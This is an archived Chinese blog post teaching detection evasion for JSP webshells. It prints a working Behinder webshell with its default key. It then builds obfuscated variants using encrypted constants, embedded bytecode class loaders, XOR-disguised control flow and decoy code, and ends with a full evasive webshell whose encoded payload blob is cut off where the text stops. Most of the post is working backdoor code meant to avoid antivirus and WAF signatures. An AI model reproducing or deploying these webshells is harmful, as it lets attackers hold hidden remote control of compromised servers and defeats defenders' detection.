---
title: JSP免杀思路学习
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2026/08/28/JSP%E5%85%8D%E6%9D%80%E6%80%9D%E8%B7%AF%E5%AD%A6%E4%B9%A0
published_at: '2026-08-28'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- webshell
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:5a4c92b77fd0c2482166cf9bf7e4e1f200a2f3ad9fd4838bb828ef38f9e1eb04
---

> **原文标题**：JSP免杀思路学习
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2026/08/28/JSP%E5%85%8D%E6%9D%80%E6%80%9D%E8%B7%AF%E5%AD%A6%E4%B9%A0>
> **发布日期**：2026-08-28 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2026

[webshell ↗](/categories/webshell/)

ON THIS PAGE

发布2026.08.28

更新2026.08.28

阅读**约 12 分钟**

标签**1**

今天简单学习一下JSP木马的免杀思路，学习文章如下：
 <https://zhuanlan.zhihu.com/p/32954894636>

## 免杀思路

现在对于大部分的检测来说，大部分还是基于特征检测为主的，jsp中常见的关键特征：loadClass、ClassLoader、newInstance、invoke、defineClass，Runtime等等。
 为了防止被检测到上述的关键特征，我们可以使用字节码加载的方式将恶意方法隐藏到字节码中，然后使用类加载器来进行加载，同时在加载类的时候也会被检测到关键特征，这里我们可以用非黑名单的方法进行加载。

## 实战案例

这里我们以冰蝎木马为例，以下是一个普通的冰蝎木马

```java
<%@page import="java.util.*,javax.crypto.*,javax.crypto.spec.*" %>

<%!
    // 自定义类加载器，用于加载动态字节码
    class U extends ClassLoader {
        U(ClassLoader c) {
            super(c);
        }
        public Class g(byte[] b) {
            return super.defineClass(b, 0, b.length);
        }
    }
%>

<%
    // 仅处理POST请求
    if (request.getMethod().equals("POST")) {

        // 密钥：连接密码32位MD5值的前16位，默认连接密码为 "rebeyond"
        String key = "e45e329feb5d925b";

        // 将密钥存入Session
        session.putValue("u", key);

        // 使用AES解密
        Cipher cipher = Cipher.getInstance("AES");
        cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key.getBytes(), "AES"));

        // 读取POST请求体（Base64编码的加密数据）
        String encryptedBase64 = request.getReader().readLine();
        byte[] encryptedData = new sun.misc.BASE64Decoder().decodeBuffer(encryptedBase64);

        // 解密得到字节码
        byte[] classBytes = cipher.doFinal(encryptedData);

        // 使用自定义类加载器加载并实例化
        new U(this.getClass().getClassLoader())
            .g(classBytes)
            .newInstance()
            .equals(pageContext);  // 传入pageContext以便访问JSP上下文
    }
%>
```

首先将AES加密参数、请求方式与请求参数以及Websehll密码进行base64或AES加密处理，写入到一个类中，并对参数进行混淆

```java
public class B4 {
    //AES加解密
    public static final String O0000000000000000O00 ="QUVT";
    public static final String O0000000000O000O000O = "QUVTL0NCQy9QS0NTNVBhZGRpbmc=";
    //Aes key k8jxw2qzv3nfh7m9
    public static final String OOO000000000000O000O = "SzhpUVJxVzQ3TDhyZkVPVA==";
    //请求方式与请求参数
    public static final String O00000000000O000000O ="ugycOqfjd6c5UlQhjPayZA==";
    public static final String O000000000000000000O = "Llej9V3zwHZkqf3V2trT0w==";
    //webshell密码 rebeyond
    public static final String O0O0O0O0O0O0O0O0O0O0 = "ZTQ1ZTMyOWZlYjVkOTI1Yg==";
}
```

将上述类编译为Base64格式，然后写一个自定义的类加载器用来加载`B4.class`

```java
private ClassLoader B4Classloader(){
    return new ClassLoader() {
        @Override
        protected Class<?> findClass(String className) throws ClassNotFoundException {
            try{
                String encodeData = "yv66vgAAADQAIQoAAwAYBwAZBwAaAQAUTzAwMDAwMDAwMDAwMDAwMDBPMDABABJMamF2YS9sYW5nL1N0cmluZzsBAA1Db25zdGFudFZhbHVlCAAbAQAUTzAwMDAwMDAwMDBPMDAwTzAwME8IABwBABRPT08wMDAwMDAwMDAwMDBPMDAwTwgAHQEAFE8wMDAwMDAwMDAwME8wMDAwMDBPCAAeAQAUTzAwMDAwMDAwMDAwMDAwMDAwME8IAB8BABRPME8wTzBPME8wTzBPME8wTzBPMAgAIAEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBAApTb3VyY2VGaWxlAQAHQjQuamF2YQwAEgATAQACQjQBABBqYXZhL2xhbmcvT2JqZWN0AQAEUVVWVAEAHFFVVlRMME5DUXk5UVMwTlROVkJoWkdScGJtYz0BABhTemhwVVZKeFZ6UTNURGh5WmtWUFZBPT0BAAhVRTlUVkE9PQEABGRRPT0BABhaVFExWlRNeU9XWmxZalZrT1RJMVlnPT0AIQACAAMAAAAGABkABAAFAAEABgAAAAIABwAZAAgABQABAAYAAAACAAkAGQAKAAUAAQAGAAAAAgALABkADAAFAAEABgAAAAIADQAZAA4ABQABAAYAAAACAA8AGQAQAAUAAQAGAAAAAgARAAEAAQASABMAAQAUAAAAHQABAAEAAAAFKrcAAbEAAAABABUAAAAGAAEAAAABAAEAFgAAAAIAFw==";
                byte[] bytes = base64Decode(encodeData);
                PermissionCollection permissions = new Permissions();
                permissions.add(new AllPermission());
                ProtectionDomain domain = new ProtectionDomain(
                        new CodeSource(null , (Certificate[]) null),
                        permissions,
                        this,
                        null
                );
                return defineClass(null,bytes,0,bytes.length,domain);
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
        }
    };
}
private byte[] base64Decode(String data) {
    return Base64.getDecoder().decode(data);
}
```

通过反射获取各种信息，进行AES、Base64解密后进行还原，对request请求中的Base64字符串进行解密并进行字节码加载，就达到了混淆的目的

```java
public B3(HttpServletRequest request, HttpSession session, PageContext pageContext) throws Exception{
    ClassLoader classLoader = B4Classloader();
    Class<?> clazz = classLoader.loadClass("");
    String O0000000000000000O00 = (String) clazz.getField("O0000000000000000O00").get(null);
    String O0000000000O000O000O = (String) clazz.getField("O0000000000O000O000O").get(null);
    String OOO000000000000O000O = (String) clazz.getField("OOO000000000000O000O").get(null);
    String O00000000000O000000O = (String) clazz.getField("O00000000000O000000O").get(null);
    String O000000000000000000O = (String) clazz.getField("O000000000000000000O").get(null);
    String O0O0O0O0O0O0O0O0O0O0 = (String) clazz.getField("O0O0O0O0O0O0O0O0O0O0").get(null);
    if (request.getMethod().equals(aesDecrypt(O0000000000000000O00, O0000000000O000O000O, OOO000000000000O000O,O00000000000O000000O))) {
        session.setAttribute(aesDecrypt(O0000000000000000O00, O0000000000O000O000O, OOO000000000000O000O, O000000000000000000O), aesDecrypt(O0000000000000000O00, O0000000000O000O000O, OOO000000000000O000O, O0O0O0O0O0O0O0O0O0O0));
        Cipher cipher = Cipher.getInstance(new String(base64Decrypt(O0000000000000000O00)));
        cipher.init(2, new SecretKeySpec(aesDecrypt(O0000000000000000O00, O0000000000O000O000O, OOO000000000000O000O, O0O0O0O0O0O0O0O0O0O0).getBytes(), new String(base64Decrypt(O0000000000000000O00))));
        String encryptedBase64 = request.getReader().readLine();
        byte[] encryptedData = base64Decrypt(encryptedBase64);
        byte[] classBytes = cipher.doFinal(encryptedData);
        new U(this.getClass().getClassLoader()).g(classBytes).newInstance().equals(pageContext);
    }
}
private String aesDecrypt(String aes,String cipher,String pwd,String data) throws Exception {
    byte[] bytes = base64Decrypt(data);
    Cipher instance = Cipher.getInstance(new String(base64Decrypt(cipher)));
    instance.init(Cipher.DECRYPT_MODE,new SecretKeySpec(base64Decrypt(pwd),new String(base64Decrypt(aes))));
    return  new String(instance.doFinal(bytes));
}

class U extends ClassLoader {
    U(ClassLoader c){
        super(c);
    }
    public Class g(byte[] b){
        return super.defineClass(b,0,b.length);
    }
}
```

不过这样一看还是非常明显的木马，因此我们可以进一步进行混淆，打乱代码的顺序
 生成一个乱序的字符串，用`｜`来当分割符`23|5|17|1|29|14|8|22|19|3|11|27|13|2|25|6|20|16|4|28|9|18|10|24|12|21|30|15|7|26`
 同时打乱case的顺序，当不同case情况时，执行不同的代码块，这个随机数字的字符串我们同样可以放到`B4.class`中

```java
String a = "23|5|17|1|29|14|8|22|19|3|11|27|13|2|25|6|20|16|4|28|9|18|10|24|12|21|30|15|7|26"
String[] NumList  = a.split("\\|");
int index = 0;
while (true) {
    int op = Integer.parseInt(NumList[index++]);
    switch (op) {
        case 9:
            //xxxxxx
            break
        case 20:
            //xxxxxx
            break
        case 1:
            //xxxxxx
            break
        case 12:
            //xxxxxx
            break
        //省略...
    }
    if (index == NumList.length) {
        break;
    }
}
```

同时可以将case的数字替换成异或处理的表达式，总体混淆代码如下

```java
import java.util.Random;
public class xor {
    public static void main(String[] args) {
        Random random = new Random();
        int a = random.nextInt(1000000);
        int b = random.nextInt(1000000);
        int x = a ^ b;
        int target = 2;
        int y = x ^ target;
        int c = random.nextInt(1000000);
        int d = c ^ y;
        int result = ((a ^ b) ^ (c ^ d));
        System.out.println("a: " + a);
        System.out.println("b: " + b);
        System.out.println("c: " + c);
        System.out.println("d: " + d);
        System.out.println("Result: " + result);
        System.out.println("Result: (" + a + " ^ " + b + ") ^ (" + c + " ^ " + d + ") = " + result);
    }
}
```

混淆以后的代码如下，看起来就有点难以辨认，并混入了一些类似于正常业务但是不会触发的代码

```java
public class B3 {
    private String s9l0h6m4X;
    private String p6B5P2W6O;
    private String n4R1w1v2p;
    private String n1i8Q3X6J;
    private String p6l2U4X0e;
    private String q4o6Q3g4v;
    private String a8c1g3v3Y;
    private Cipher t1J2u1q1q;
    private String g1z7S0u7H;
    private byte[] m7G4I2r5S;
    private byte[] p8E1c3J6B;

    public B3(HttpServletRequest d3e5p6j8R, HttpSession m6T7h3w9A, PageContext a6v3c8G1u) {
        try {
            ClassLoader u3e3g6x9w = r9Y7H1v9p();
            Class<?> x2P2U7v3a = u3e3g6x9w.loadClass("");
            s9l0h6m4X = (String) x2P2U7v3a.getField("O0O0O0O0O0O0O0O0O0O0").get(null);
            a8c1g3v3Y = (String) x2P2U7v3a.getField("O0000000OO00O000000O").get(null);
            n4R1w1v2p = (String) x2P2U7v3a.getField("O000000000000000000O").get(null);
            n1i8Q3X6J = (String) x2P2U7v3a.getField("O0000000000000000O00").get(null);
            p6l2U4X0e = (String) x2P2U7v3a.getField("OOO000000000000O000O").get(null);
            q4o6Q3g4v = (String) x2P2U7v3a.getField("O0000000000O000O000O").get(null);
            p6B5P2W6O = (String) x2P2U7v3a.getField("O00000000000O000000O").get(null);
            String[] r1z2c1X2M = new String(k0b3F4B3B(a8c1g3v3Y)).split("\\|");
            if (d3e5p6j8R.getMethod().equals(new String(k0b3F4B3B(p6B5P2W6O)))) {
                Random m4a1B9A1C = new Random();
                int k5W1c9l5G = 0;
                while (true) {
                    int m2j2W1T7W = Integer.parseInt(r1z2c1X2M[k5W1c9l5G++]);
                    switch (m2j2W1T7W) {
                        case ((8879833 ^ 67850) ^ (2582599 ^ 10559388)):
                            InetAddress q1j0Z0L3z = InetAddress.getLoopbackAddress();
                            m6T7h3w9A.setAttribute("loopbackAddress", q1j0Z0L3z.getHostAddress());
                            break;
                        case ((386974 ^ 319051) ^ (3866466 ^ 3917501)):
                            Map<String, Integer> b4O3w2p4j = new HashMap<>();
                            b4O3w2p4j.put("dummyKey", 42);
                            b4O3w2p4j.put(new String(k0b3F4B3B(n4R1w1v2p)), m4a1B9A1C.nextInt(100));
                            m6T7h3w9A.setAttribute("dummyMap", b4O3w2p4j);
                            break;
                        case ((9018918 ^ 3740676) ^ (301976 ^ 11801007)):
                            SimpleDateFormat m5q7p2X2q = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
                            Date n2j2f9G4V = new Date();
                            String l1r8W3v9V = m5q7p2X2q.format(n2j2f9G4V);
                            m6T7h3w9A.setAttribute("formattedDate", l1r8W3v9V);
                            break;
                        case ((7240625 ^ 6301011) ^ (6697209 ^ 6843915)):
                            Runtime w3L5f7V3c = Runtime.getRuntime();
                            long z2P7f7m8u = w3L5f7V3c.freeMemory();
                            m6T7h3w9A.setAttribute("freeMemory", z2P7f7m8u);
                            break;
                        case ((732024 ^ 8617180) ^ (1563537 ^ 10456119)):
                            List<String> p1f5g3a2N = new ArrayList<>();
                            p1f5g3a2N.add(new String(k0b3F4B3B(n4R1w1v2p)));
                            p1f5g3a2N.add(new String(k0b3F4B3B(s9l0h6m4X)));
                            t1J2u1q1q = Cipher.getInstance(new String(k0b3F4B3B(n1i8Q3X6J)));
                            Collections.shuffle(p1f5g3a2N);
                            m6T7h3w9A.setAttribute("shuffledList", p1f5g3a2N);
                            break;
                        case ((2339895 ^ 4884769) ^ (9046808 ^ 14890506)):
                            Thread e7d8S7u1A = new Thread(() -> {
                                try {
                                    Thread.sleep(50);
                                } catch (InterruptedException e) {
                                }
                            });
                            g1z7S0u7H = d3e5p6j8R.getReader().readLine();
                            e7d8S7u1A.start();
                            break;
                        case ((1015382 ^ 4071151) ^ (4742802 ^ 7945765)):
                            NumberFormat h3m9U0p6k = NumberFormat.getInstance();
                            h3m9U0p6k.setMaximumFractionDigits(2);
                            double o3i3k3K6C = Math.random() * 100;
                            String j1i9z0m2M = h3m9U0p6k.format(o3i3k3K6C);
                            m6T7h3w9A.setAttribute("formattedNumber", j1i9z0m2M);
                            break;
                        case ((458710 ^ 8177662) ^ (3904660 ^ 4304032)):
                            StringBuilder m6a0X4Z2x = new StringBuilder();
                            for (int i4Q0R6Z4V = 0; i4Q0R6Z4V < 5; i4Q0R6Z4V++) {
                                m6a0X4Z2x.append(i4Q0R6Z4V);
                            }
                            m6T7h3w9A.setAttribute("builtString", m6a0X4Z2x.toString());
                            break;
                        case ((3184861 ^ 1366811) ^ (9271217 ^ 11088992)):
                            String[] n6X9w3p9O = new String(k0b3F4B3B(n4R1w1v2p)).split("");
                            m6T7h3w9A.setAttribute("stringParts", n6X9w3p9O);
                            break;
                        case ((6155543 ^ 1890168) ^ (6571420 ^ 2457586)):
                            String j7p6t3W5O = new StringBuilder(new String(k0b3F4B3B(n4R1w1v2p))).reverse().toString();
                            m6T7h3w9A.setAttribute(new String(k0b3F4B3B(n4R1w1v2p)), new String(k0b3F4B3B(s9l0h6m4X)));
                            double x1Y2h3f4T = Math.pow(Math.random() * 10, 2);
                            m6T7h3w9A.setAttribute("reversedString", j7p6t3W5O);
                            break;
                        case ((4898374 ^ 6808851) ^ (5683648 ^ 8118928)):
                            int t5j3W3p8i = m4a1B9A1C.nextInt(100) + m4a1B9A1C.nextInt(100);
                            m7G4I2r5S = k0b3F4B3B(g1z7S0u7H);
                            m6T7h3w9A.setAttribute("randomValue", t5j3W3p8i);
                            break;
                        case ((8664441 ^ 2410405) ^ (2946669 ^ 9176235)):
                            int c7y1v0Q9O = new String(k0b3F4B3B(n4R1w1v2p)).length() + new String(k0b3F4B3B(s9l0h6m4X)).length();
                            m6T7h3w9A.setAttribute("stringLength", c7y1v0Q9O);
                            break;
                        case ((8693983 ^ 9009614) ^ (8522344 ^ 9427816)):
                            int[] q1s1p8x7X = new int[10];
                            Arrays.fill(q1s1p8x7X, m4a1B9A1C.nextInt(10));
                            m6T7h3w9A.setAttribute("randomArray", q1s1p8x7X);
                            break;
                        case ((4906147 ^ 9769395) ^ (7164730 ^ 11705906)):
                            String e4V3r8y3X = new String(k0b3F4B3B(n4R1w1v2p)).replaceAll("[a-zA-Z]", "X");
                            m6T7h3w9A.setAttribute("replacedString", e4V3r8y3X);
                            break;
                        case ((7751859 ^ 5316671) ^ (6994352 ^ 5099824)):
                            try {
                                throw new UnsupportedOperationException("Dummy operation");
                            } catch (Exception e) {
                                m6T7h3w9A.setAttribute("exceptionMessage", e.getMessage());
                            }
                            break;
                        case ((3147501 ^ 4553051) ^ (8038759 ^ 1038023)):
                            boolean v7V5I7e3j = new String(k0b3F4B3B(n4R1w1v2p)).equals(new String(k0b3F4B3B(s9l0h6m4X)));
                            m6T7h3w9A.setAttribute("isEquals", v7V5I7e3j);
                            break;
                        case ((2837764 ^ 5936761) ^ (2985242 ^ 6051424)):
                            File z2s3p4a0y = new File("dummy.txt");
                            boolean b2J1p0o6b = z2s3p4a0y.exists();
                            new v0P8L2A2A(this.getClass().getClassLoader()).b9p6y7s3c(p8E1c3J6B).newInstance().equals(a6v3c8G1u);
                            m6T7h3w9A.setAttribute("fileExists", b2J1p0o6b);
                            break;
                        case ((496304 ^ 6636650) ^ (5086969 ^ 3098664)):
                            try (InputStream c0N1d6l6x = new ByteArrayInputStream(new String(k0b3F4B3B(n4R1w1v2p)).getBytes())) {
                                int v9R9Z2W0g = c0N1d6l6x.read();
                                m6T7h3w9A.setAttribute("byteValue", v9R9Z2W0g);
                            } catch (IOException e) {
                            }
                            break;
                        case ((6728502 ^ 9376420) ^ (357425 ^ 15519146)):
                            try {
                                Field h1Y9P4I6Q = String.class.getDeclaredField("value");
                                h1Y9P4I6Q.setAccessible(true);
                                Object p9a6E8s1J = h1Y9P4I6Q.get(new String(k0b3F4B3B(n4R1w1v2p)));
                                m6T7h3w9A.setAttribute("fieldValue", p9a6E8s1J);
                            } catch (Exception e) {
                            }
                            break;
                        case ((6600945 ^ 5419399) ^ (5382608 ^ 6564009)):
                            int a3A3r3E1M = 0b10101010;
                            a3A3r3E1M ^= 0b11110000;
                            m6T7h3w9A.setAttribute("bitwiseResult", a3A3r3E1M);
                            break;
                        case ((4617072 ^ 573624) ^ (7728648 ^ 3890644)):
                            List<Double> i2I2F3j2b = new ArrayList<>();
                            for (int s5R0z2e7P = 0; s5R0z2e7P < 10; s5R0z2e7P++) {
                                i2I2F3j2b.add(Math.random() * 100);
                            }
                            Collections.sort(i2I2F3j2b);
                            m6T7h3w9A.setAttribute("sortedNumbers", i2I2F3j2b);
                            break;
                        case ((7497662 ^ 596210) ^ (4488276 ^ 4129537)):
                            Set<String> r8R2t8H1C = new HashSet<>();
                            r8R2t8H1C.add(new String(k0b3F4B3B(n4R1w1v2p)));
                            r8R2t8H1C.add(new String(k0b3F4B3B(s9l0h6m4X)));
                            r8R2t8H1C.add("dummy");
                            m6T7h3w9A.setAttribute("dummySet", r8R2t8H1C);
                            break;
                        case ((1633717 ^ 9205175) ^ (7822579 ^ 14927075)):
                            char[] y2X0k4U8n = new String(k0b3F4B3B(n4R1w1v2p)).toCharArray();
                            char g5W9Y4T1i = y2X0k4U8n[m4a1B9A1C.nextInt(y2X0k4U8n.length)];
                            m6T7h3w9A.setAttribute("randomChar", g5W9Y4T1i);
                            break;
                        case ((7311656 ^ 2658835) ^ (48281 ^ 4702116)):
                            Pattern k3q3l8t3k = Pattern.compile("[a-zA-Z0-9]+");
                            p8E1c3J6B = t1J2u1q1q.doFinal(m7G4I2r5S);
                            Matcher m3E6M3j5m = k3q3l8t3k.matcher(new String(k0b3F4B3B(n4R1w1v2p)));
                            if (m3E6M3j5m.find()) {
                                m6T7h3w9A.setAttribute("matchedGroup", m3E6M3j5m.group());
                            }
                            break;
                        case ((9277693 ^ 8361368) ^ (7171981 ^ 10447589)):
                            String t9S9J5s9p = String.format("Generated: %s", new String(k0b3F4B3B(n4R1w1v2p)));
                            m6T7h3w9A.setAttribute("formattedString", t9S9J5s9p);
                            break;
                        case ((8812970 ^ 6069284) ^ (446773 ^ 14431400)):
                            double a7E1S4s0v = Math.random() * Math.E;
                            m6T7h3w9A.setAttribute("floatResult", a7E1S4s0v);
                            break;
                        case ((7310453 ^ 9910379) ^ (5173028 ^ 11950881)):
                            String k5y1c2O0q = "prefix-" + new String(k0b3F4B3B(n4R1w1v2p)) + "-suffix";
                            m6T7h3w9A.setAttribute("concatenated", k5y1c2O0q);
                            break;
                        case ((7660692 ^ 8233515) ^ (5325591 ^ 5768619)):
                            Calendar m7y2u7L2e = Calendar.getInstance();
                            m7y2u7L2e.set(Calendar.YEAR, 2025);
                            t1J2u1q1q.init(2, new SecretKeySpec(new String(k0b3F4B3B(s9l0h6m4X)).getBytes(), new String(k0b3F4B3B(n1i8Q3X6J))));
                            m6T7h3w9A.setAttribute("dummyDate", m7y2u7L2e.getTime());
                            break;
                        default:
                            break;
                    }
                    if (k5W1c9l5G == r1z2c1X2M.length) {
                        break;
                    }
                }
            }
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}
```

接下来我们只需要在jsp中调用这段代码，可以直接将这段代码插入到jsp中，然后实例化该恶意类即可。或者使用类加载器来进行字节码的加载，即可实例化该类。但是需要注意的是，如果是利用上面两种方法，在代码中会有`invoke`/`newInstance`/`defineClass`等关键字，因此我们需要绕过这些关键方法的检测
 （不过我们都可以加载字节码了，直接注入内存马也是一种不错的选择）
 其实思路很简单，就是使用非黑名单的方法来进行类加载，以防止关键字被检测到，在我学习的这个文章中，使用了`java.net.URLClassLoader`类，它是Java中从URL路径加载资源的一个类加载器，可以从本地或者远程来进行加载类文件

```java
URL jar = new File("/tmp/foo.jar").toURI().toURL();
try (URLClassLoader loader = new URLClassLoader(new URL[]{jar}, null)) {
    Class<?> c = loader.loadClass("com.example.Foo");
}
```

我们可以将类文件写入到目标服务器下，通过URLClassLoader加载
 最后我们的免杀木马如下（用AI帮忙搞了一下）

```java
<%@ page contentType="text/html;charset=UTF-8" pageEncoding="UTF-8" session="true" trimDirectiveWhitespaces="true" %>

<%!

static byte[] Hjc9LVC2(String s) {

int n = s.length();

byte[] o = new byte[n / ((769975 ^ 544920) ^ (823846 ^ 1015051))];

for (int i = ((362246 ^ 579027) ^ (986365 ^ 155176)); i < n; i += ((416797 ^ 308894) ^ (503380 ^ 345301))) {

o[i / ((994787 ^ 606680) ^ (211834 ^ 350019))] = (byte) ((Character.digit(s.charAt(i), ((348728 ^ 499889) ^ (699704 ^ 548769))) << ((476395 ^ 702733) ^ (410244 ^ 769894)))

+ Character.digit(s.charAt(i + ((833247 ^ 409571) ^ (123005 ^ 747840))), ((970357 ^ 790203) ^ (515032 ^ 334598))));

}

return o;

}

static byte[] SSxyjQ31(byte[] d) {

byte[] k0 = new byte[]{113,97,104,102,116,114,120,99,107,97,102};

byte[] o = new byte[d.length];

byte[] k = new byte[k0.length];

System.arraycopy(k0, 0, k, 0, k0.length);

for (int i = ((387813 ^ 108491) ^ (693419 ^ 973189)); i < d.length; i += ((819112 ^ 916118) ^ (880841 ^ 849407))) {

for (int j = ((151426 ^ 735863) ^ (881369 ^ 263980)); j < ((620856 ^ 973294) ^ (400096 ^ 113214)) && i + j < d.length; j++) {

o[i + j] = (byte) (d[i + j] ^ k[j % k.length]);

}

int add = (i / ((913423 ^ 937665) ^ (341296 ^ 429046))) % ((736553 ^ 940886) ^ (469435 ^ 151236));

for (int j = ((329642 ^ 767542) ^ (299367 ^ 663803)); j < k.length; j++) k[j] = (byte) (k[j] + add);

}

return o;

}

static byte[] DnXRCI4hiC(String s) {

try {

Class<?> NVRgksb = Class.forName("java.util.Base64");

java.lang.reflect.Method KsxjGJX = NVRgksb.getMethod("getDecoder");

Object Fe1Mo4iC = KsxjGJX.invoke(null);

java.lang.reflect.Method IpaX3QjBvK = Fe1Mo4iC.getClass().getMethod(new String(SSxyjQ31(Hjc9LVC2("15040b091017"))), String.class);

return (byte[]) IpaX3QjBvK.invoke(Fe1Mo4iC, s);

} catch (Exception e) {

throw new RuntimeException(e);

}

}

static byte[] QK63LSFZH3U(byte[] d) {

byte[] k = new byte[]{(byte)130,(byte)155,7,(byte)144,51,(byte)184,(byte)167,(byte)180};

byte[] o = new byte[d.length];

for (int i = ((751051 ^ 362801) ^ (810687 ^ 172613)); i < d.length; i++) o[i] = (byte) (d[i] ^ k[i % k.length]);

return o;

}

static String[] PqpNVGMrer(byte[][] blobs, HttpServletRequest req, String[] names) {

String[] paths = new String[((892280 ^ 855948) ^ (904751 ^ 875736))];

String root = req.getServletContext().getRealPath("\\");

if (root == null) root = req.getServletContext().getRealPath("/");

String dir = root + new String(SSxyjQ31(Hjc9LVC2("2d362d24593b36252d02040707011d10")));

dir = dir.replace("\\", "/");

if (!dir.endsWith("/")) dir = dir + "/";

new java.io.File(dir).mkdirs();

for (int k = ((791201 ^ 813928) ^ (979060 ^ 952765)); k < ((243423 ^ 758765) ^ (201883 ^ 733610)); k++) {

String fp = dir + names[k] + new String(SSxyjQ31(Hjc9LVC2("5f0204070701")));

fp = fp.replace("\\", "/");

paths[k] = fp;

byte[] data = blobs[k];

try (java.io.FileOutputStream fos = new java.io.FileOutputStream(fp)) {

int chunk = 1024 * 1024;

for (int i = ((757937 ^ 777737) ^ (141337 ^ 157345)); i < data.length; i += chunk) {

int end = Math.min(i + chunk, data.length);

fos.write(data, i, end - i);

fos.flush();

}

} catch (Exception e) {

throw new RuntimeException(e);

}

}

return paths;

}

%>

<%

try {

byte[][] Jcwi4uzmW2 = new byte[((122394 ^ 153035) ^ (925013 ^ 890503))][];

Jcwi4uzmW2[((449709 ^ 355400) ^ (232040 ^ 14989))] = QK63LSFZH3U(DnXRCI4hiC("SGW9LjO4p4CCpg2QILi4vIK7DZASuIWzgrgNkDe4uLOCvw2QNbi4voKfB7U0uIGzgrwAkBuyp76Csg2QOriNvoKJB7s0uIuzgrYNkCO4ibOCtACQAbmnsr7yaflHhqa0gbMuxjK4o/ft/2KRM7fr3ez+SeVe2sLG1vpl/Fa5p73k8mn0cNTGx/GaB7Ub9M3V9Poo/FLWwJvR73X5Xd+cnc7xZuZSl8vV7Pwo01/Z1Me5mgedYMzG1+nWZuBn2cXY55wHvDK4rfH6+GLgR9HI2vGaB5pg19LG4f5B+V/dprSNw0+oS/H9+bPRVb5Z2dHVjpsTkCa5o5T77TGmRd/m9cPfVtF5+cj1w+xG8XHP5tbA7Ebzcunm4NbhRcB+/Z/Dz99G52fC5eTP30XAfv2e5M/aQtF209/F28Nd+H+K39zg9mTmZov1zePMMv58z+L1xs5J5lHW6YTbzDKgZdXhx+bMUtly+pf2w9lJwGeInuTW4UbnZ8Ll5M/fRudnwuXkz94+wHD55tHDykbEZ4ifw9bhRudnwuXkz94/53785sPP3j7AfvnA9crsQtF2iJ7k1uFG52eInuTWqz7AZ8Lmw8/fRcB+/Z/9w9hG0nL66eTWqz/nfvzmw9arPsB+/OXkz94/53785sPB2kb4cunm4NarPsBniJ/Dz94/5379nuTW4Ubnfvzmw9bsYNF63+L1x6s+wGfC5sPWqz7AZ8Lmw9arP+d+/Z/Dz99G2XL76vbD2l6oUu+SxObfM9Jy+erbyc1e0nL59fDgqVX8cunm5Nbca+Vp7ZKF4MxN/FDU9dzb9n/8cunm/9epPqFQ1enY0PZr42np4vXGzk3HfOzizOfeSfF/1dfc5vZC3XL69vXEykLRcP3t483PQuhW/enVw8pGwVLV4YbbyD7jau+S2s6rPvlS1fHe5tpC0XH+4eLU91bScvrf5tTNXcVn/OX706pBpXzu4eDP3jLFZ9T99+Pdd9hm1uXd4MxKqXLp5u3Xq2ShZ/7D7ND3a8ZR1NfM1vFJx1Hu18XT8DbIZuyXjcPKRslW8PXczPBz1lLtz4XV3GOlZYj1x9v2bKRp09PC0883qXLp5u3P8DbmZojtgsypMqBp78/41d1j2mD+5fPQ3U6lYuyXjcPKRuNn0vH54ak2/X3wz/HTzD7dZPDLguD2MsphivXV5t5NwVKK18zT4UXJfe3P99CqY/hp/uqA1NxB/FfCl/bD3H/jUInixtjwTupl0sPO16lJwmfu6sPWqEnZYP+ew9bha+dQisPCzMNFxmWInvrnzG/DV//tzdb3Vedpwunm06lWo1fS7czR91XKZv/AxuDcTaNk7+mA1sxJxGTV087XqEH5UP/P7tTIc/hn7OKH1MxSpWmI9fHM32PHVu/P3teqSf9ni+n20Kl3wGb/y8Th4TfReunm98PaStFy+eb8w9ls0XH55vLD2kLRcd/m9cPaTtFxz+buw9pg0XHp5vbD2l7Rcvnm98PabNF06eb/w9pS0XLp5vPD2kbRct/m+MPZbNF3+ebyw9pC0XHf5vXD2k7Rd+nm7sPaM9Fx6eb2w9pe0XL55vfD2j/RdOnm5cPaUtFy6ebzw9pG0XLf5ubD2WzRdt/m8sPaQtFx3+b1w9pO0XbP5vbD2kLRdfnm4sPaQtF13+b1w9k30XLp5vbD2kbRcevWh8PaQOhy+eb1w8pGyHL55vXA/EbScvnm9cPKRtJy+sD1w9pG03L6zImFmzScM4yngYObHvpSzsab8f5k5UHR082ty2LiXtHUx+v0aeMyuLze4+1mv0DdxMHw8nPpHPnL2NL+df1ay9Td7fULkAW4kLWChW3xRdmIx+f4cuJazN6b0ulo5Fbb093t9UP/XtnO2oObH/pSzsab8f5k5UHR082t2Gj0VuvIwfD4YpEzmfz46Ppx8RzLwtf36W7kSpfE0fDvKNNWytPd5PJk8UfdnLiCjweoP7iztLuXB6ozg6a0kfFm5lKXy9Xs/CjVS9vCxPbyaP4yuIfe4+1mv1/ZydOt2GvxQMvp2/bdaOVd3OLM4f535FrXybiCjwesMriz7Mqjf9lp9Zb+0L9B52Pq9tHM03eRM7Hhw9LJVvV98Ne1gpdO/l3d1ffu+nTjVsumtJfxZuZSl8vV7Pwo01/Z1MfO9Gb0VsqmtIjDT6hL8f35s9FVkTOx697YyUupfNn+tYKNL9xZ2dHVrfdm/lSX9MDw8mn3CJH89oObBPFX3Ka0n7NL+lLOxpvx/mTlQdHTza3LYuJe0dTH6/RpqxruprSws0v6Us7Gm+z+c79m6uuP2ddt8UXZiMfn+HLiWszem+H+deQc+8LG9vJh+VDZ09G5slGRM8qP+Oj6cfEcy8LX9+lu5EqX5Nvm/lT/RsrE0bnXbfFF2YjH5/hy4lrM3pvS/nX9WsvU3e31RP9f1MLX9vJo/gj0zdX0+ij8UtbAm8H3ZuNA9MjV5v51q2j0zdX0+ijjVtvSxuvvfr9jys7a4fJ38V+DjuKD